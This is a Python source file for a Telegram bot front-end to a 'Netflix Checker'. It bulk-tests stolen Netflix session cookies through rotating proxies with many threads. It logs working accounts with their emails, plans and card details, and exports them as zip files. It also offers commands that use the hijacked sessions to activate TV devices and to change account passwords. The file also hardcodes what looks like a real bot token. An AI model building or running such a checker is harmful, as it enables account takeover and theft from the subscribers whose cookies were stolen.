"""bot.py — Telegram front-end for Netflix Checker v8.2."""

import asyncio
import contextlib
import html
import io
import logging
import os
import re
import sqlite3
import threading
import time
import zipfile
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass, field
from datetime import datetime
from pathlib import Path

from telegram import InlineKeyboardButton, InlineKeyboardMarkup, Update
from telegram.constants import ParseMode
from telegram.error import BadRequest, RetryAfter, TelegramError
from telegram.ext import (
    ApplicationBuilder,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

from checker import (
    CheckResult,
    ProxyPool,
    auto_parse_cookies,
    build_hits_zip,
    change_password,
    check_proxy,
    check_with_retry,
    format_clean_cookie,
    format_netscape_cookie,
    init_db,
    parse_proxy,
    save_hit_db,
    split_cookies_from_text,
    tv_activate,
)

# ============================================================
# ==================== CONFIG ================================
# ============================================================

TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "8715756346:AAHXSSsgz2MYp8PhaZY88NUpbwfqgRxvLDA").strip()
ALLOWED_USER_IDS = {
    int(x) for x in os.environ.get("ALLOWED_USER_IDS", "").replace(" ", "").split(",")
    if x.strip().isdigit()
}

DATA_DIR = Path(os.environ.get("DATA_DIR", "./data"))
DATA_DIR.mkdir(parents=True, exist_ok=True)
DB_PATH = str(DATA_DIR / "hits.db")

MAX_THREADS = int(os.environ.get("MAX_THREADS", "100"))
DEFAULT_THREADS = int(os.environ.get("DEFAULT_THREADS", "20"))
DEFAULT_RETRIES = int(os.environ.get("DEFAULT_RETRIES", "3"))
MAX_COOKIES_PER_JOB = int(os.environ.get("MAX_COOKIES_PER_JOB", "50000"))

logging.basicConfig(
    format="%(asctime)s %(levelname)s %(name)s: %(message)s",
    level=os.environ.get("LOG_LEVEL", "INFO"),
)
log = logging.getLogger("nftg")


# ============================================================
# ==================== STATE =================================
# ============================================================

class State:
    def __init__(self):
        self.flows = {}          # user_id -> active flow dict
        self.jobs = {}           # chat_id -> CheckJob
        self.proxy_pool = ProxyPool()
        self.hits_cache = []     # CheckResult list from last run
        self.default_threads = DEFAULT_THREADS
        self.default_retries = DEFAULT_RETRIES


ST = State()


@dataclass
class CheckJob:
    chat_id: int
    cookies: list
    threads: int
    retries: int
    proxy_pool: ProxyPool
    stop: threading.Event = field(default_factory=threading.Event)
    done: bool = False
    results: list = field(default_factory=list)
    total: int = 0
    checked: int = 0
    hits: int = 0
    ultra: int = 0
    premium: int = 0
    standard: int = 0
    basic: int = 0
    other: int = 0
    error: int = 0
    bad: int = 0
    blocked: int = 0
    started: float = 0.0
    message_id: int = None

    def __post_init__(self):
        self.total = len(self.cookies)


# ============================================================
# ==================== AUTH ==================================
# ============================================================

def restricted(func):
    async def wrapper(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
        u = update.effective_user
        c = update.effective_chat
        m = update.effective_message
        if not u or not c:
            return
        if c.type != "private":
            if m:
                await m.reply_text("Private chat only.")
            return
        if not ALLOWED_USER_IDS:
            if m:
                await m.reply_text(
                    f"⛔ No allowlist configured.\nYour ID: <code>{u.id}</code>\n"
                    "Set <code>ALLOWED_USER_IDS</code> on Railway to this number.",
                    parse_mode=ParseMode.HTML,
                )
            return
        if u.id not in ALLOWED_USER_IDS:
            if m:
                await m.reply_text(
                    f"⛔ Not authorised. Your ID: <code>{u.id}</code>",
                    parse_mode=ParseMode.HTML,
                )
            return
        return await func(update, ctx)

    wrapper.__name__ = func.__name__
    return wrapper


# ============================================================
# ==================== FORMATTING ============================
# ============================================================

def esc(v) -> str:
    return html.escape(str(v), quote=False)


def fmt_eta(s: float) -> str:
    s = max(0, int(s))
    return f"{s // 60}m {s % 60:02d}s"


def progress_text(job: CheckJob) -> str:
    elapsed = max(time.monotonic() - job.started, 0.001)
    rate = job.checked / elapsed
    rem = (job.total - job.checked) / rate if rate > 0 else 0
    pct = (job.checked / job.total * 100) if job.total else 0
    proxy_info = ""
    if job.proxy_pool.has:
        alive = len(job.proxy_pool)
        proxy_info = (
            f"\n🌐 Proxies alive: <b>{alive}</b>/{job.proxy_pool.initial_total}"
            f" · killed: {job.proxy_pool.killed_count}"
        )
    return (
        f"⏳ <b>Checking…</b> {job.checked}/{job.total} ({pct:.0f}%)\n"
        f"💎 HIT <b>{job.hits}</b> "
        f"({job.ultra}👑 {job.premium}⭐ {job.standard}✳️ {job.basic}✴️ {job.other})\n"
        f"❌ bad {job.bad} · ⚠️ err {job.error} · 🚫 blocked {job.blocked}\n"
        f"👥 {job.threads}w · {rate:.1f}/s · ETA {fmt_eta(rem)}"
        f"{proxy_info}"
    )


def format_hit(r: CheckResult) -> str:
    icon = {"HIT": "🟢", "ON_HOLD": "🟡", "FREE": "🔵"}.get(r.status, "⚪️")
    cd = (
        f"{r.country_code} - {r.country_name}"
        if r.country_name and r.country_name != r.country_code
        else r.country_code
    )
    lines = [
        f"{icon} <b>{esc(r.status)}</b> · {esc(r.plan)}",
        f"📧 <code>{esc(r.email)}</code>",
        f"🌍 {esc(cd)}",
    ]
    if r.price not in ("Unknown", "N/A", ""):
        lines.append(f"💳 {esc(r.price)}")
    if r.next_billing not in ("Unknown", "N/A", ""):
        lines.append(f"📅 {esc(r.next_billing)}")
    if r.video_quality not in ("N/A", ""):
        lines.append(f"📺 {esc(r.video_quality)} × {esc(r.screens)}")
    if r.profiles:
        lines.append(f"👥 {r.profiles}: {esc(r.profile_names)}")
    if r.extra_members:
        lines.append(f"➕ {r.extra_members} extra")
    if r.card_display not in ("N/A", ""):
        lines.append(f"🏦 {esc(r.card_display)}")
    if r.member_since not in ("Unknown", "N/A", ""):
        lines.append(f"🗓 {esc(r.member_since)}")
    if r.login_url and r.login_url != "N/A":
        lines.append(
            f'🔗 <a href="{html.escape(r.login_url)}">open</a>'
        )
    if r.cookie:
        c = r.cookie[:900]
        lines.append(
            f"🍪 <code>{esc(c)}{'…' if len(r.cookie) > 900 else ''}</code>"
        )
    return "\n".join(lines)


async def extract_text(msg) -> str:
    if not msg:
        return ""
    if msg.document:
        doc = msg.document
        name = (doc.file_name or "").lower()
        mime = doc.mime_type or ""
        if not (
            name.endswith((".txt", ".json", ".zip")) or mime.startswith("text/")
        ):
            return ""
        if doc.file_size and doc.file_size > 50 * 1024 * 1024:
            return ""
        data = await (await doc.get_file()).download_as_bytearray()
        if name.endswith(".zip"):
            cookies = []
            try:
                with zipfile.ZipFile(io.BytesIO(bytes(data)), "r") as z:
                    for nm in z.namelist():
                        if nm.endswith((".txt", ".json")):
                            cookies.extend(
                                split_cookies_from_text(
                                    z.read(nm).decode("utf-8", "ignore")
                                )
                            )
            except Exception:
                pass
            return "\n\n".join(cookies)
        return bytes(data).decode("utf-8", "ignore")
    return msg.text or msg.caption or ""


def dedupe(items):
    seen, out = set(), []
    for x in items:
        x = x.strip()
        if x and x not in seen:
            seen.add(x)
            out.append(x)
    return out


# ============================================================
# ==================== JOB RUNNER ============================
# ============================================================

async def _hit_sender(bot, chat_id: int, queue: asyncio.Queue):
    while True:
        result = await queue.get()
        if result is None:
            break
        try:
            await bot.send_message(
                chat_id,
                format_hit(result),
                parse_mode=ParseMode.HTML,
                disable_web_page_preview=True,
            )
        except RetryAfter as e:
            await asyncio.sleep(float(e.retry_after) + 1)
            with contextlib.suppress(TelegramError):
                await bot.send_message(
                    chat_id, format_hit(result), parse_mode=ParseMode.HTML
                )
        except TelegramError as e:
            log.warning("send failed: %s", e)
        await asyncio.sleep(1.0)


async def _progress_reporter(bot, chat_id: int, job: CheckJob):
    while not job.done:
        await asyncio.sleep(3)
        if not job.message_id:
            continue
        try:
            await bot.edit_message_text(
                progress_text(job),
                chat_id=chat_id,
                message_id=job.message_id,
                parse_mode=ParseMode.HTML,
                disable_web_page_preview=True,
            )
        except RetryAfter:
            pass
        except (BadRequest, TelegramError):
            pass


async def _run_job(bot, job: CheckJob):
    job.started = time.monotonic()
    queue = asyncio.Queue()
    sender = asyncio.create_task(_hit_sender(bot, job.chat_id, queue))
    reporter = asyncio.create_task(_progress_reporter(bot, job.chat_id, job))

    ck_queue = asyncio.Queue()
    for c in job.cookies:
        ck_queue.put_nowait(c)

    async def worker():
        while True:
            try:
                cookie = ck_queue.get_nowait()
            except asyncio.QueueEmpty:
                return
            if job.stop.is_set():
                return
            try:
                result = await asyncio.to_thread(
                    check_with_retry,
                    cookie,
                    job.proxy_pool,
                    job.retries,
                    job.stop,
                )
            except Exception as e:
                result = CheckResult(
                    status="ERROR",
                    msg=str(e),
                    cookie=format_clean_cookie(cookie),
                )
            job.checked += 1
            job.results.append(result)
            st = result.status
            if st in ("HIT", "ON_HOLD", "FREE"):
                job.hits += 1
                if result.tier == "ULTRA_PREMIUM":
                    job.ultra += 1
                elif result.tier == "PREMIUM":
                    job.premium += 1
                elif result.tier == "STANDARD":
                    job.standard += 1
                elif result.tier == "BASIC":
                    job.basic += 1
                else:
                    job.other += 1
                ST.hits_cache.append(result)
                save_hit_db(result, DB_PATH)
                queue.put_nowait(result)
            elif st == "BLOCKED":
                job.blocked += 1
            elif st == "ERROR":
                job.error += 1
            else:
                job.bad += 1

    workers = [asyncio.create_task(worker()) for _ in range(job.threads)]
    try:
        await asyncio.gather(*workers, return_exceptions=True)
    finally:
        queue.put_nowait(None)
        job.done = True
        await asyncio.gather(sender, return_exceptions=True)
        reporter.cancel()
        with contextlib.suppress(Exception):
            await reporter

    elapsed = time.monotonic() - job.started
    stopped = " (stopped)" if job.stop.is_set() else ""
    summary = (
        f"🏁 <b>Finished{stopped}</b> in {fmt_eta(elapsed)}\n"
        f"Checked: <b>{job.checked}</b>/{job.total}\n"
        f"💎 HIT: <b>{job.hits}</b> "
        f"({job.ultra}👑 {job.premium}⭐ {job.standard}✳️ {job.basic}✴️ {job.other})\n"
        f"❌ bad: {job.bad} · ⚠️ err: {job.error} · 🚫 blocked: {job.blocked}\n\n"
        f"/export — download all hits\n/tv — activate TV code\n/password — change password"
    )
    try:
        if job.message_id:
            await bot.edit_message_text(
                summary,
                chat_id=job.chat_id,
                message_id=job.message_id,
                parse_mode=ParseMode.HTML,
            )
        else:
            await bot.send_message(
                job.chat_id, summary, parse_mode=ParseMode.HTML
            )
    except TelegramError as e:
        log.warning("summary failed: %s", e)


async def launch_job(update: Update, ctx: ContextTypes.DEFAULT_TYPE, cookies):
    chat_id = update.effective_chat.id
    msg = update.effective_message
    existing = ST.jobs.get(chat_id)
    if existing and not existing.done:
        await msg.reply_text("A job is already running. Use /stop first.")
        return
    cookies = dedupe(cookies)[:MAX_COOKIES_PER_JOB]
    if not cookies:
        await msg.reply_text("No usable cookies found.")
        return

    job = CheckJob(
        chat_id=chat_id,
        cookies=cookies,
        threads=min(ST.default_threads, MAX_THREADS),
        retries=ST.default_retries,
        proxy_pool=ST.proxy_pool,
    )
    ST.jobs[chat_id] = job

    status = await msg.reply_text(
        f"🚀 Job started\n"
        f"Cookies: <b>{job.total}</b> · workers: <b>{job.threads}</b> · "
        f"retries: <b>{job.retries}</b> · "
        f"proxies: <b>{len(job.proxy_pool) or 'direct'}</b>",
        parse_mode=ParseMode.HTML,
    )
    job.message_id = status.message_id
    asyncio.create_task(_run_job(ctx.bot, job))


# ============================================================
# ==================== COMMANDS ==============================
# ============================================================

async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.effective_message.reply_text(
        "🍿 <b>Netflix Checker v8.2 — Telegram</b>\n\n"
        "• Send a <code>.txt</code> file (blank-line-separated or one-per-line)\n"
        "• Or paste cookies directly\n"
        "• Or reply to a cookie with /check\n\n"
        "/proxies — manage proxies\n"
        "/threads N · /retries N\n"
        "/status · /stop\n"
        "/hits · /export · /clearhits\n"
        "/tv — activate TV code\n"
        "/password — change password\n"
        "/id — your ID",
        parse_mode=ParseMode.HTML,
    )


async def cmd_help(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await cmd_start(update, ctx)


async def cmd_id(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    u = update.effective_user
    await update.effective_message.reply_text(
        f"User ID: <code>{u.id}</code>\nChat ID: <code>{update.effective_chat.id}</code>",
        parse_mode=ParseMode.HTML,
    )


@restricted
async def cmd_check(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    msg = update.effective_message
    text = ""
    if msg.reply_to_message:
        text = await extract_text(msg.reply_to_message)
    if not text and ctx.args:
        text = " ".join(ctx.args)
    if not text.strip():
        await msg.reply_text(
            "Reply to a cookie/file with /check, or /check <cookie>"
        )
        return
    cookies = split_cookies_from_text(text)
    await launch_job(update, ctx, cookies)


@restricted
async def cmd_status(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    job = ST.jobs.get(update.effective_chat.id)
    if not job:
        await update.effective_message.reply_text("No job.")
        return
    await update.effective_message.reply_text(
        progress_text(job),
        parse_mode=ParseMode.HTML,
        disable_web_page_preview=True,
    )


@restricted
async def cmd_stop(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    job = ST.jobs.get(update.effective_chat.id)
    if not job or job.done:
        await update.effective_message.reply_text("Nothing running.")
        return
    job.stop.set()
    await update.effective_message.reply_text("🛑 Stopping…")


@restricted
async def cmd_threads(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args or not ctx.args[0].isdigit():
        await update.effective_message.reply_text(
            f"Current: {ST.default_threads} (max {MAX_THREADS}). Usage: /threads 30"
        )
        return
    ST.default_threads = max(1, min(int(ctx.args[0]), MAX_THREADS))
    await update.effective_message.reply_text(f"Threads → {ST.default_threads}")


@restricted
async def cmd_retries(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args or not ctx.args[0].isdigit():
        await update.effective_message.reply_text(
            f"Current: {ST.default_retries}. Usage: /retries 5"
        )
        return
    ST.default_retries = max(1, min(int(ctx.args[0]), 10))
    await update.effective_message.reply_text(f"Retries → {ST.default_retries}")


# ---- proxies ----

async def _test_proxies_parallel(proxies):
    with ThreadPoolExecutor(max_workers=min(60, max(4, len(proxies)))) as ex:
        results = list(ex.map(check_proxy, proxies))
    return [(p, lat) for p, (ok, m, lat) in zip(proxies, results) if ok]


@restricted
async def cmd_proxies(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    msg = update.effective_message
    args = ctx.args or []

    if not args:
        alive = ST.proxy_pool.get_alive_proxies()
        if not alive:
            await msg.reply_text(
                "No proxies set.\n\n"
                "/proxies add <list> — also works as reply to text/file\n"
                "/proxies test — retest\n"
                "/proxies clear — remove"
            )
            return
        shown = "\n".join(f"• <code>{esc(p)}</code>" for p in alive[:20])
        await msg.reply_text(
            f"🌐 <b>{len(alive)}/{ST.proxy_pool.initial_total}</b> proxies:\n{shown}",
            parse_mode=ParseMode.HTML,
        )
        return

    sub = args[0].lower()

    if sub == "clear":
        ST.proxy_pool = ProxyPool()
        await msg.reply_text("Proxies cleared.")
        return

    if sub == "test":
        alive = ST.proxy_pool.get_alive_proxies()
        if not alive:
            await msg.reply_text("No proxies to test.")
            return
        await msg.reply_text(f"Testing {len(alive)} proxies…")
        working = await _test_proxies_parallel(alive)
        ST.proxy_pool.set_working(working)
        await msg.reply_text(f"✅ {len(working)}/{len(alive)} alive.")
        return

    if sub == "add":
        raw = " ".join(args[1:]) if len(args) > 1 else ""
        if not raw and msg.reply_to_message:
            raw = await extract_text(msg.reply_to_message) or ""
        raw = raw or ""
        proxies = [
            p.strip()
            for line in raw.splitlines()
            for p in line.split(",")
            if p.strip()
        ]
        proxies = [p for p in proxies if parse_proxy(p)]
        if not proxies:
            await msg.reply_text("No valid proxies found.")
            return
        await msg.reply_text(f"Testing {len(proxies)} proxies…")
        working = await _test_proxies_parallel(proxies)
        ST.proxy_pool.set_working(working)
        await msg.reply_text(
            f"✅ {len(working)}/{len(proxies)} alive and loaded.\n"
            f"Failed: {len(proxies) - len(working)}",
            parse_mode=ParseMode.HTML,
        )
        return

    # fallback: treat all args as proxy list
    proxies = [
        p.strip()
        for line in " ".join(args).splitlines()
        for p in line.split(",")
        if p.strip()
    ]
    proxies = [p for p in proxies if parse_proxy(p)]
    if not proxies:
        await msg.reply_text("Unknown subcommand. Use /proxies add|test|clear")
        return
    await msg.reply_text(f"Testing {len(proxies)} proxies…")
    working = await _test_proxies_parallel(proxies)
    ST.proxy_pool.set_working(working)
    await msg.reply_text(f"✅ {len(working)}/{len(proxies)} alive and loaded.")


# ---- hits ----

@restricted
async def cmd_hits(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    try:
        conn = sqlite3.connect(DB_PATH)
        rows = conn.execute(
            "SELECT email, tier, country, plan, price, timestamp "
            "FROM hits ORDER BY timestamp DESC LIMIT 30"
        ).fetchall()
        total = conn.execute("SELECT COUNT(*) FROM hits").fetchone()[0]
        conn.close()
    except Exception as e:
        await update.effective_message.reply_text(f"DB error: {e}")
        return
    if not rows:
        await update.effective_message.reply_text("No hits stored.")
        return
    lines = [f"🗂 <b>{total}</b> hits (latest {len(rows)}):\n"]
    for email, tier, cc, plan, price, ts in rows:
        lines.append(
            f"• <code>{esc(email)}</code> — {esc(plan)} · {esc(tier)} · {esc(cc)}"
        )
    await update.effective_message.reply_text(
        "\n".join(lines),
        parse_mode=ParseMode.HTML,
        disable_web_page_preview=True,
    )


@restricted
async def cmd_export(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    try:
        conn = sqlite3.connect(DB_PATH)
        rows = conn.execute(
            "SELECT email, tier, country, plan, price, login_url, cookie "
            "FROM hits ORDER BY timestamp DESC"
        ).fetchall()
        conn.close()
    except Exception as e:
        await update.effective_message.reply_text(f"DB error: {e}")
        return
    if not rows:
        await update.effective_message.reply_text("No hits to export.")
        return

    results = []
    for email, tier, cc, plan, price, url, cookie in rows:
        r = CheckResult(
            status="HIT",
            email=email,
            tier=tier,
            country_code=cc,
            plan=plan,
            price=price,
            login_url=url,
            cookie=cookie,
        )
        results.append(r)

    buf = build_hits_zip(results)
    await update.effective_message.reply_document(
        document=buf,
        filename=f"hits_{datetime.now():%Y%m%d_%H%M%S}.zip",
        caption=f"{len(results)} hits",
    )


@restricted
async def cmd_clearhits(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    conn = sqlite3.connect(DB_PATH)
    conn.execute("DELETE FROM hits")
    conn.commit()
    conn.close()
    ST.hits_cache = []
    await update.effective_message.reply_text("🧹 Cleared.")


# ---- TV activation flow ----

@restricted
async def cmd_tv(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    hits = ST.hits_cache[-100:]
    if not hits:
        await update.effective_message.reply_text(
            "No hits yet. Run /check first."
        )
        return
    buttons = [
        [InlineKeyboardButton(f"{h.email} — {h.plan}", callback_data=f"tv:{i}")]
        for i, h in enumerate(hits[:30])
    ]
    buttons.append(
        [InlineKeyboardButton(f"Try ALL ({len(hits)})", callback_data="tv:all")]
    )
    await update.effective_message.reply_text(
        "📺 Pick a cookie for TV activation:",
        reply_markup=InlineKeyboardMarkup(buttons),
    )


async def on_tv_pick(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id
    data = q.data.split(":", 1)[1]
    if data == "all":
        hits = ST.hits_cache[-100:]
    else:
        hits = [ST.hits_cache[int(data)]]
    ST.flows[uid] = {"type": "tv", "step": "await_code", "hits": hits}
    await q.edit_message_text(
        f"Selected {len(hits)} cookie(s).\n"
        f"Now send the numeric TV code (e.g. 12345678)."
    )


async def _heartbeat(msg, text: str):
    while True:
        await asyncio.sleep(6)
        try:
            await msg.edit_text(text)
        except TelegramError:
            pass


async def _run_tv(update: Update, ctx: ContextTypes.DEFAULT_TYPE, hits, code: str):
    msg = await update.effective_message.reply_text(
        f"⏳ Activating code <code>{code}</code> with {len(hits)} cookie(s)…",
        parse_mode=ParseMode.HTML,
    )
    hb = asyncio.create_task(
        _heartbeat(msg, f"⏳ Still trying {len(hits)} cookie(s)…")
    )
    try:
        success, message, email = await asyncio.to_thread(
            tv_activate,
            [(h.email, h.cookie) for h in hits],
            code,
            ST.proxy_pool,
            None,
            None,
        )
    finally:
        hb.cancel()
        with contextlib.suppress(Exception):
            await hb

    if success:
        await msg.edit_text(f"✅ {message}", parse_mode=ParseMode.HTML)
    else:
        await msg.edit_text(f"❌ {message}")


# ---- password flow ----

@restricted
async def cmd_password(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    hits = ST.hits_cache[-100:]
    if not hits:
        await update.effective_message.reply_text(
            "No hits yet. Run /check first."
        )
        return
    buttons = [
        [InlineKeyboardButton(f"{h.email} — {h.plan}", callback_data=f"pw:{i}")]
        for i, h in enumerate(hits[:30])
    ]
    await update.effective_message.reply_text(
        "🔐 Pick a cookie to change password for:",
        reply_markup=InlineKeyboardMarkup(buttons),
    )


async def on_pw_pick(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id
    idx = int(q.data.split(":", 1)[1])
    hit = ST.hits_cache[idx]
    ST.flows[uid] = {
        "type": "pw",
        "step": "await_old",
        "hit": hit,
        "old": None,
        "new": None,
    }
    await q.edit_message_text(
        f"Selected: <code>{esc(hit.email)}</code>\n\n"
        f"Send the <b>current password</b>. I'll delete your message after reading.",
        parse_mode=ParseMode.HTML,
    )


async def _run_pw(update: Update, ctx: ContextTypes.DEFAULT_TYPE, hit, old, new):
    msg = await update.effective_message.reply_text("⏳ Changing password…")
    parsed = auto_parse_cookies(hit.cookie)
    nfid = parsed.get("NetflixId", "")

    if not nfid:
        await msg.edit_text("❌ Could not extract NetflixId from cookie.")
        return

    proxy = ST.proxy_pool.get() if ST.proxy_pool.has else None
    success, message = await asyncio.to_thread(
        change_password, nfid, old, new, proxy
    )
    if success:
        await msg.edit_text(f"✅ {message}")
    else:
        await msg.edit_text(f"❌ {message}")


# ---- generic handlers ----

@restricted
async def handle_document(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    msg = update.effective_message
    uid = update.effective_user.id
    if uid in ST.flows:
        return
    text = await extract_text(msg)
    if not text:
        return
    cookies = split_cookies_from_text(text)
    if not cookies:
        await msg.reply_text("No cookies found in that file.")
        return
    await launch_job(update, ctx, cookies)


@restricted
async def handle_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    msg = update.effective_message
    uid = update.effective_user.id
    text = msg.text or ""

    # ---- flow intercept ----
    flow = ST.flows.get(uid)
    if flow:
        if flow["type"] == "tv" and flow["step"] == "await_code":
            code = re.sub(r"\D", "", text)[:12]
            if not code:
                await msg.reply_text("Send digits only.")
                return
            ST.flows.pop(uid, None)
            await _run_tv(update, ctx, flow["hits"], code)
            return

        if flow["type"] == "pw":
            if flow["step"] == "await_old":
                flow["old"] = text
                flow["step"] = "await_new"
                with contextlib.suppress(TelegramError):
                    await msg.delete()
                await update.effective_chat.send_message(
                    "Now send the <b>new password</b>. I'll delete your message.",
                    parse_mode=ParseMode.HTML,
                )
                return
            if flow["step"] == "await_new":
                flow["new"] = text
                with contextlib.suppress(TelegramError):
                    await msg.delete()
                ST.flows.pop(uid, None)
                await _run_pw(update, ctx, flow["hit"], flow["old"], text)
                return

    # ---- cookie check ----
    if (
        "NetflixId=" in text
        or "nfvdid=" in text
        or "|NetflixId" in text
    ):
        cookies = split_cookies_from_text(text)
        await launch_job(update, ctx, cookies)


# ---- error handler ----

async def on_error(update, ctx: ContextTypes.DEFAULT_TYPE):
    log.exception("Unhandled error", exc_info=ctx.error)


# ============================================================
# ==================== BOOTSTRAP =============================
# ============================================================

async def post_init(app):
    init_db(DB_PATH)
    loop = asyncio.get_running_loop()
    loop.set_default_executor(
        ThreadPoolExecutor(max_workers=MAX_THREADS, thread_name_prefix="chk")
    )
    await app.bot.set_my_commands(
        [
            ("start", "Help"),
            ("check", "Start checking (reply or /check <cookie>)"),
            ("proxies", "Manage proxies"),
            ("threads", "Set worker count"),
            ("retries", "Set retry count"),
            ("status", "Job status"),
            ("stop", "Stop job"),
            ("hits", "Recent hits"),
            ("export", "Download hits zip"),
            ("clearhits", "Clear DB"),
            ("tv", "TV activation"),
            ("password", "Change password"),
            ("id", "Your user ID"),
        ]
    )
    log.info(
        "Ready. allowlist=%s threads=%s retries=%s",
        sorted(ALLOWED_USER_IDS) or "EMPTY",
        ST.default_threads,
        ST.default_retries,
    )


def main():
    if not TOKEN:
        raise SystemExit("TELEGRAM_BOT_TOKEN not set")

    app = (
        ApplicationBuilder()
        .token(TOKEN)
        .concurrent_updates(True)
        .post_init(post_init)
        .build()
    )

    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("help", cmd_help))
    app.add_handler(CommandHandler("id", cmd_id))
    app.add_handler(CommandHandler("check", cmd_check))
    app.add_handler(CommandHandler("status", cmd_status))
    app.add_handler(CommandHandler("stop", cmd_stop))
    app.add_handler(CommandHandler("threads", cmd_threads))
    app.add_handler(CommandHandler("retries", cmd_retries))
    app.add_handler(CommandHandler("proxies", cmd_proxies))
    app.add_handler(CommandHandler("proxy", cmd_proxies))
    app.add_handler(CommandHandler("hits", cmd_hits))
    app.add_handler(CommandHandler("export", cmd_export))
    app.add_handler(CommandHandler("clearhits", cmd_clearhits))
    app.add_handler(CommandHandler("tv", cmd_tv))
    app.add_handler(CommandHandler("password", cmd_password))

    app.add_handler(CallbackQueryHandler(on_tv_pick, pattern=r"^tv:"))
    app.add_handler(CallbackQueryHandler(on_pw_pick, pattern=r"^pw:"))
    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text))
    app.add_error_handler(on_error)

    log.info("Starting polling…")
    app.run_polling(drop_pending_updates=True)


if __name__ == "__main__":
    main()
